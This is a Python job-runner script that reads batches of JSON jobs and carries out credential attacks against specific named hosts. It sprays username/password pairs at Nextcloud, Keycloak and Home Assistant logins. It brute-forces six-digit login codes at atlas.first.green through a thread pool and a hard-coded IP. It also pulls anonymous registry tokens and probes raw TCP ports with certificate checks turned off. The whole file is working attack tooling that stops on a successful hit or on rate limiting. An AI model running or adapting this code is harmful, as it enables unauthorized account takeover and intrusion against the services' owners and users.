import json,base64,subprocess,os,sys,time,tempfile,socket,ssl
from urllib.parse import urlparse

batch=os.environ.get("BATCH","default")
jf=os.environ.get("JOBS_FILE","jobs_%s.json"%batch)
if not os.path.exists(jf): jf="jobs.json"
raw=json.load(open(jf))
jobs=raw.get("jobs",raw) if isinstance(raw,dict) else raw

def run(cmd,t=30):
    try:
        p=subprocess.run(cmd,capture_output=True,timeout=t)
        return p.stdout.decode("utf-8","replace"), p.stderr.decode("utf-8","replace")
    except Exception as e:
        return "","EXC "+str(e)

def do_ws(j):
    u=urlparse(j["url"]); host=u.hostname; port=u.port or (443 if u.scheme=="https" else 80)
    path=u.path or "/"
    if u.query: path+="?"+u.query
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    s=socket.create_connection((host,port),timeout=int(j.get("timeout",10)))
    if u.scheme=="https": s=ctx.wrap_socket(s,server_hostname=host)
    key=base64.b64encode(os.urandom(16)).decode()
    req=(f"GET {path} HTTP/1.1\r\nHost: {j.get('host',host)}\r\n"
         "Upgrade: websocket\r\nConnection: Upgrade\r\n"
         f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
         "Origin: https://home-assistant.k.blob.team\r\n"
         "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36\r\n\r\n")
    s.sendall(req.encode())
    s.settimeout(float(j.get("read_timeout",3)))
    data=b""
    t0=time.time()
    try:
        sep=False
        while len(data)<int(j.get("max_body",8192)) and time.time()-t0<float(j.get("timeout",8)):
            chunk=s.recv(4096)
            if not chunk: break
            data+=chunk
            if b"\r\n\r\n" in data:
                sep=True
                # got headers; keep reading frames briefly
                if len(data)>data.index(b"\r\n\r\n")+8: break
    except Exception: pass
    try: s.close()
    except Exception: pass
    return data

def reg_token(svc,scope):
    u=f"https://git.blob.team/jwt/auth?account=anonymous&service={svc}&scope={scope}"
    out,err=run(["curl","-sS","-k","-m","20","--http1.1","-w","\n%{http_code}",u],30)
    try:
        code=out.rsplit("\n",1)[-1].strip(); body=out[:out.rfind("\n")]
        j=json.loads(body); t=j.get("token","")
        return t, (code, body[:300] if not t else "")
    except Exception:
        return "", ("?", out[:300]+" | "+err[:200])

def do_reg(j):
    repo=j["repo"]; action=j.get("action","manifest")
    svc=j.get("service","container_registry")
    tok,tinfo=reg_token(svc, f"repository:{repo}:pull")
    if not tok: return 0,"https://git.blob.team/jwt/auth","",("no-token "+str(tinfo))[:600].encode()
    if action=="tags": url=f"https://registry.blob.team/v2/{repo}/tags/list"
    elif action=="manifest": url=f"https://registry.blob.team/v2/{repo}/manifests/{j['ref']}"
    elif action=="blob": url=f"https://registry.blob.team/v2/{repo}/blobs/{j['digest']}"
    else: url=j["url"]
    accept=j.get("accept","application/vnd.docker.distribution.manifest.v2+json, application/vnd.docker.distribution.manifest.list.v2+json, application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v1+json")
    base=tempfile.mktemp(prefix="rg_",dir="/tmp"); hpath,bpath=base+".hdr",base+".body"
    timeout=str(int(j.get("timeout",30)))
    cmd=["curl","-sS","-k","-m",timeout,"--http1.1","-D",hpath,"-o",bpath,"-w","%{http_code}","-H","Authorization: Bearer "+tok,"-H","Accept: "+accept]
    if j.get("follow"): cmd.append("-L")
    if j.get("range"): cmd+=["-r",j["range"]]
    cmd.append(url)
    out,err=run(cmd,int(j.get("timeout",30))+15)
    hdr=open(hpath,"rb").read(8000).decode("utf-8","replace") if os.path.exists(hpath) else ""
    body=open(bpath,"rb").read() if os.path.exists(bpath) else b""
    for f in (hpath,bpath):
        try: os.remove(f)
        except Exception: pass
    return (out.split("|")[0] if out else "000"), url, hdr, body


UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
def post_json(url, obj, extra=None, resolve=None):
    base=tempfile.mktemp(prefix="p_",dir="/tmp"); bp=base+".in"
    open(bp,"wb").write(json.dumps(obj).encode())
    cmd=["curl","-sS","-k","-m","20","--http1.1"]
    if resolve:
        h=urlparse(url).hostname
        cmd+=["--connect-to",f"{h}:443:{resolve}:443"]
    cmd+=["-X","POST","-H","Content-Type: application/json","-H","Accept: application/json","-H","User-Agent: "+UA,"-H","Origin: "+url.split("/auth/")[0] if "/auth/" in url else "","--data-binary","@"+bp,"-w","\n%{http_code}",url]
    out,err=run(cmd,35)
    try: os.remove(bp)
    except Exception: pass
    code=out.rsplit("\n",1)[-1].strip(); body=out[:out.rfind("\n")] if "\n" in out else ""
    return code, body, err

def do_ha_login(j):
    base=j["base"].rstrip("/"); cid=j.get("client_id", base+"/")
    steps=[]
    rsv=j.get("resolve")
    c1,b1,e1=post_json(base+"/auth/login_flow", {"client_id":cid,"handler":["homeassistant",None],"redirect_uri":cid}, resolve=rsv)
    steps.append({"step":"start","code":c1,"body":b1[:1500]})
    fid=""
    try: fid=json.loads(b1).get("flow_id","")
    except Exception: pass
    if fid:
        c2,b2,e2=post_json(base+"/auth/login_flow/"+fid, {"client_id":cid,"username":j["username"],"password":j["password"]}, resolve=rsv)
        steps.append({"step":"login","code":c2,"body":b2[:1500]})
        try:
            r2=json.loads(b2)
            if r2.get("type")=="create_entry" and r2.get("result"):
                c3,b3,e3=post_json(base+"/auth/token", {"client_id":cid,"grant_type":"authorization_code","code":r2["result"]}, resolve=rsv)
                steps.append({"step":"token","code":c3,"body":b3[:2000]})
        except Exception: pass
    return json.dumps({"username":j["username"],"steps":steps},ensure_ascii=False).encode()


def do_nc_spray(j):
    base=j.get("base","https://cloud.blob.team").rstrip("/")
    path=j.get("path","/ocs/v2.php/cloud/user?format=json")
    timeout=int(j.get("timeout",45)); slp=int(j.get("sleep_ms",400))
    out=[]
    for k,pr in enumerate(j["pairs"]):
        user,pw=pr[0],pr[1]
        if k and slp: time.sleep(slp/1000.0)
        token=base64.b64encode((user+":"+pw).encode()).decode()
        cmd=["curl","-sS","-k","-m",str(timeout),"--http1.1","-o","-","-w","\n%{http_code}|%{remote_ip}|%{time_total}",
             "-H","OCS-APIRequest: true","-H","Accept: application/json","-H","User-Agent: "+UA,
             "-H","Authorization: Basic "+token]
        for kk,vv in (j.get("headers") or {}).items(): cmd+=["-H",f"{kk}: {vv}"]
        cmd.append(base+path)
        o,e=run(cmd,timeout+20)
        if "\n" in o: body,tail=o.rsplit("\n",1)
        else: body,tail="",o
        parts=(tail.split("|")+["","",""])[:3]
        out.append({"i":k,"user":user,"pw":pw,"code":parts[0],"remote_ip":parts[1],"tt":parts[2],"body":body[:300],"err":e[-150:]})
        if parts[0] in ("429","000"): break
        if parts[0]=="200" and '"statuscode":100' in body.replace(" ",""): break
    return json.dumps({"pairs":out},ensure_ascii=False).encode()


def do_tcp(j):
    host=j["host"]; port=int(j["port"]); timeout=float(j.get("timeout",5))
    send=bytes.fromhex(j["hex"]) if j.get("hex") else (j.get("data","") or "").encode()
    s=socket.create_connection((host,port),timeout=timeout); s.settimeout(timeout)
    if j.get("tls"):
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s=ctx.wrap_socket(s,server_hostname=j.get("sni") or host)
    pre=b""
    if j.get("read_first"):
        try: pre=s.recv(2048)
        except Exception: pass
    if send: s.sendall(send)
    data=b""; t0=time.time()
    while time.time()-t0<timeout and len(data)<int(j.get("max_read",4096)):
        try: c=s.recv(4096)
        except Exception: break
        if not c: break
        data+=c
    try: s.close()
    except Exception: pass
    return json.dumps({"host":host,"port":port,"pre":pre[:400].decode('latin1'),"recv_hex":data[:600].hex(),"recv_txt":data[:600].decode('latin1'),"n":len(data)},ensure_ascii=False).encode()

def do_nc_login(j):
    import re
    from urllib.parse import quote
    base=j.get("base","https://cloud.blob.team").rstrip("/")
    jar="/tmp/.ncjar_"+''.join(c if c.isalnum() else '_' for c in (j.get("jar","nc")+str(j.get("seq",""))))
    try: os.remove(jar)
    except Exception: pass
    gcmd=["curl","-sS","-k","-m","20","-c",jar,"-b",jar,"-A",UA,"-H","Accept: text/html,application/xhtml+xml","-w","\n%{http_code}"]
    if j.get("resolve"): gcmd+=["--connect-to",f"cloud.blob.team:443:{j['resolve']}:443"]
    gcmd.append(base+"/index.php/login?direct=1")
    out,err=run(gcmd,30)
    code=out.rsplit("\n",1)[-1].strip() if "\n" in out else "000"
    m=re.search(r'data-requesttoken="([^"]+)"',out)
    tok=m.group(1) if m else ""
    data="user="+quote(j["username"])+"&password="+quote(j["password"])+"&requesttoken="+quote(tok)+"&redirect_url="
    bp=tempfile.mktemp(prefix="nci_",dir="/tmp"); hp=tempfile.mktemp(prefix="nch_",dir="/tmp"); op=tempfile.mktemp(prefix="nco_",dir="/tmp")
    open(bp,"w").write(data)
    pcmd=["curl","-sS","-k","-m","25","-c",jar,"-b",jar,"-A",UA,"-X","POST","-H","Content-Type: application/x-www-form-urlencoded","-H","Origin: "+base,"-H","Referer: "+base+"/index.php/login?direct=1","-D",hp,"-o",op,"-w","%{http_code}|%{url_effective}|%{redirect_url}"]
    if j.get("resolve"): pcmd+=["--connect-to",f"cloud.blob.team:443:{j['resolve']}:443"]
    pcmd+=["--data-binary","@"+bp, base+"/index.php/login"]
    out2,err2=run(pcmd,40)
    hdr=open(hp,"rb").read(3000).decode("utf-8","replace") if os.path.exists(hp) else ""
    body=open(op,"rb").read() if os.path.exists(op) else b""
    for f in (bp,hp,op,jar):
        try: os.remove(f)
        except Exception: pass
    return json.dumps({"user":j["username"],"get_code":code,"token":bool(tok),"post":out2,"err":err2[-200:],"hdr":hdr[:1500],"body_head":body[:800].decode("utf-8","replace")},ensure_ascii=False).encode()

def do_kc_login(j):
    """Keycloak two-step login probe: GET auth -> parse form action -> POST pairs sequentially with shared cookie jar."""
    import html as _html, urllib.parse as _up, re
    auth_url=j["auth_url"]; pairs=j.get("pairs",[])
    ua=j.get("ua","Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")
    tmo=int(j.get("timeout",25)); slp=float(j.get("sleep_ms",1200))/1000.0
    jar=tempfile.mktemp(prefix="kcj_",dir="/tmp")
    def curl(url, method="GET", data=None, hdrs=None, t=tmo):
        base=tempfile.mktemp(prefix="kc_",dir="/tmp"); hpath,bpath=base+".hdr",base+".body"
        cmd=["curl","-sS","-k","-m",str(t),"--http1.1","-A",ua,"-X",method,"-D",hpath,"-o",bpath,"-w","%{http_code}|%{time_total}","-c",jar,"-b",jar,"-H","Accept-Language: cs-CZ,cs;q=0.9,en;q=0.8"]
        for k,v in (hdrs or {}).items(): cmd+=["-H",f"{k}: {v}"]
        if data is not None: cmd+=["--data-binary",data]
        cmd.append(url)
        code=""; tt=""; err=""
        try:
            p=subprocess.run(cmd,capture_output=True,timeout=t+15)
            out=p.stdout.decode("utf-8","replace").strip(); parts=(out.split("|")+["",""])[:2]; code,tt=parts
            err=p.stderr.decode("utf-8","replace").strip()[-160:]
        except Exception as e:
            err="EXC "+str(e)
        h=open(hpath,"rb").read().decode("utf-8","replace") if os.path.exists(hpath) else ""
        b=open(bpath,"rb").read() if os.path.exists(bpath) else b""
        for f in (hpath,bpath):
            try: os.remove(f)
            except Exception: pass
        return code, tt, h, b, err
    steps=[]; action=None; code=""; tt=""; err=""
    for att in range(int(j.get("get_retry",3))):
        code,tt,h,b,err=curl(auth_url)
        t=b.decode("utf-8","replace")
        m=re.search(r'<form[^>]*action="([^"]+)"', t)
        if code=="200" and m and "kc-form-login" in t:
            action=_html.unescape(m.group(1)); break
        time.sleep(1.5)
    steps.append({"step":"get","code":code,"tt":tt,"len":len(b),"has_action":bool(action),"err":err})
    if action:
        for i,(user,pw) in enumerate(pairs):
            data="username="+_up.quote(user,safe="")+"&password="+_up.quote(pw,safe="")+"&credentialId="
            code,tt,h,b,err=curl(action,"POST",data,{"Content-Type":"application/x-www-form-urlencoded","Origin":"https://login.blob.team","Referer":"https://login.blob.team/realms/ctmsso/protocol/openid-connect/auth"})
            t=b.decode("utf-8","replace")
            locs=re.findall(r'(?im)^Location:\s*(.*)$',h); loc=locs[-1].strip() if locs else ""
            hit = code in ("301","302","303") and "code=" in loc
            m=re.search(r'<form[^>]*action="([^"]+)"', t)
            inv = ("Invalid username or password" in t) or ("Neplatn" in t)
            steps.append({"i":i,"user":user,"pw":pw,"code":code,"tt":tt,"len":len(b),"invalid":inv,"loc":loc[:220],"hit":hit,"newaction":bool(m),"err":err})
            if hit:
                break
            if m: action=_html.unescape(m.group(1))
            elif code!="200":
                break
            time.sleep(slp)
    try: os.remove(jar)
    except Exception: pass
    return json.dumps({"steps":steps},ensure_ascii=False).encode("utf-8")



def do_atlas_burst(j):
    """Burst POST /api/v2/auth/login/code/ from the runner. j: lid,n,concurrency,start|random,base,resolve,timeout"""
    import concurrent.futures, random as _r, threading
    lid=j["lid"]; n=int(j.get("n",200)); conc=int(j.get("concurrency",8))
    base=j.get("base","https://atlas.first.green/api/v2/auth/login/code/")
    resolve=j.get("resolve","77.240.189.60")
    tmo=int(j.get("timeout",12))
    ua=j.get("ua","Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")
    if j.get("codes"):
        codes=[str(c).zfill(6) for c in j["codes"]]
    else:
        st=int(j.get("start", _r.randrange(1000000)))
        codes=['%06d'%((st+k)%1000000) for k in range(n)]
    def one(c):
        body='{"login_id":"%s","code":"%s","client":"atlas"}'%(lid,c)
        bp=tempfile.mktemp(prefix="ab_",dir="/tmp")
        try: open(bp,"w").write(body)
        except Exception: pass
        cmd=["curl","-sS","-k","-m",str(tmo),"--http1.1","-X","POST","-A",ua,"-H","Content-Type: application/json","-H","Accept: application/json, text/plain, */*","-H","Origin: https://atlas.first.green","-H","Referer: https://atlas.first.green/","--data-binary","@"+bp,"-w","\n%{http_code}"]
        if resolve: cmd[1:1]=["--connect-to","atlas.first.green:443:%s:443"%resolve]
        cmd.append(base)
        cd="000"; bd=""
        try:
            p=subprocess.run(cmd,capture_output=True,timeout=tmo+8)
            o=p.stdout.decode("utf-8","replace")
            if "\n" in o: bd,cd=o.rsplit("\n",1)
            else: bd,cd="",o
        except Exception: pass
        try: os.remove(bp)
        except Exception: pass
        return c, cd.strip(), bd
    import collections
    res=collections.Counter(); hit=None; samples=[]; lock=threading.Lock()
    t0=time.time()
    with concurrent.futures.ThreadPoolExecutor(max_workers=conc) as ex:
        for c,cd,bd in ex.map(one, codes):
            with lock:
                res[cd]+=1
                if cd=="200" and hit is None: hit={"code":c,"body":bd[:2000]}
                if cd not in ("400",) and len(samples)<12: samples.append([c,cd,bd[:200]])
    return json.dumps({"lid":lid,"n":len(codes),"codes":dict(res),"hit":hit,"samples":samples,"first":codes[:1],"last":codes[-1:],"elapsed":round(time.time()-t0,1)},ensure_ascii=False).encode()

def do_http(j):
    url=j["url"]; method=j.get("method","GET").upper(); hdrs=j.get("headers") or {}
    timeout=int(j.get("timeout",20)); slp=int(j.get("sleep_ms",0))
    if slp: time.sleep(slp/1000.0)
    base=tempfile.mktemp(prefix="h_",dir="/tmp"); hpath,bpath,ipath=base+".hdr",base+".body",base+".in"
    cmd=["curl","-sS","-k","-m",str(timeout),"-X",method,"-D",hpath,"-o",bpath,"-w","%{http_code}|%{url_effective}|%{remote_ip}|%{time_total}"]
    if j.get("http11"): cmd.insert(1,"--http1.1")
    if j.get("resolve"):
        h=urlparse(url).hostname
        cmd[1:1]=["--connect-to",f"{h}:443:{j['resolve']}:443"]
    if j.get("follow",True): cmd.append("-L")
    if j.get("compressed",True): cmd.append("--compressed")
    if j.get("jar"):
        jf="/tmp/.jar_"+''.join(c if c.isalnum() else '_' for c in j["jar"])
        cmd+=["-b",jf,"-c",jf]
    for k,v in hdrs.items(): cmd+=["-H",f"{k}: {v}"]
    if j.get("body_b64") is not None:
        open(ipath,"wb").write(base64.b64decode(j["body_b64"])); cmd+=["--data-binary","@"+ipath]
    cmd.append(url)
    t0=time.time(); err=""; out=""
    try:
        p=subprocess.run(cmd,capture_output=True,timeout=timeout+15)
        out=p.stdout.decode("utf-8","replace").strip(); err=p.stderr.decode("utf-8","replace").strip()[-300:]
    except Exception as e: err="EXC "+str(e)
    parts=(out.split("|")+["","","",""])[:4]; code,eff,rpip,tt=parts
    hdr=open(hpath,"rb").read(20000).decode("utf-8","replace") if os.path.exists(hpath) else ""
    body=open(bpath,"rb").read() if os.path.exists(bpath) else b""
    for f in (hpath,bpath,ipath):
        try: os.remove(f)
        except Exception: pass
    return {"seq":j.get("seq"),"type":"http","http_code":code,"effective_url":eff,"remote_ip":rpip,"time_total":tt,"elapsed":round(time.time()-t0,2),"err":err,"hdr":hdr,"body":body}

ip,_=run(["curl","-sS","-m","10","https://api.ipify.org"],15)
res={"batch":batch,"runner_ip":ip.strip() or "unknown","ts":int(time.time()),"count":len(jobs),"results":[]}
for j in jobs:
    typ=j.get("type","http"); seq=j.get("seq")
    max_body=int(j.get("max_body",400000))
    if typ=="ws":
        body=do_ws(j)
        r={"seq":seq,"type":"ws","body_len":len(body),"hdr":"","http_code":"","effective_url":j.get("url"),"err":""}
    elif typ=="reg":
        code,url,hdr,body=do_reg(j)
        r={"seq":seq,"type":"reg","http_code":code,"effective_url":url,"hdr":hdr,"err":""}
    elif typ=="nc_spray":
        body=do_nc_spray(j)
        r={"seq":seq,"type":"nc_spray","http_code":"","effective_url":j.get("base"),"hdr":"","err":""}
    elif typ=="nc_login":
        body=do_nc_login(j)
        r={"seq":seq,"type":"nc_login","http_code":"","effective_url":j.get("base"),"hdr":"","err":""}
    elif typ=="ha_login":
        body=do_ha_login(j)
        r={"seq":seq,"type":"ha_login","http_code":"","effective_url":j.get("base"),"hdr":"","err":""}
    elif typ=="tcp":
        body=do_tcp(j)
        r={"seq":seq,"type":"tcp","http_code":"","effective_url":f"{j.get('host')}:{j.get('port')}","hdr":"","err":""}
    elif typ=="atlas_burst":
        body=do_atlas_burst(j)
        r={"seq":seq,"type":"atlas_burst","http_code":"200","effective_url":j.get("base","atlas"),"hdr":"","err":""}
    elif typ=="kc_login":
        body=do_kc_login(j)
        r={"seq":seq,"type":"kc_login","http_code":"","effective_url":j.get("auth_url"),"hdr":"","err":""}
    else:
        r=do_http(j)
        body=r.pop("body")
    if len(body)>max_body: r["body_truncated"]=True; body=body[:max_body]
    r["body_len"]=r.get("body_len",len(body)); r["body_b64"]=base64.b64encode(body).decode()
    res["results"].append(r)
os.makedirs("results",exist_ok=True)
open("results/"+batch+".json","w").write(json.dumps(res,ensure_ascii=False))
print("DONE",batch,ip,len(jobs))
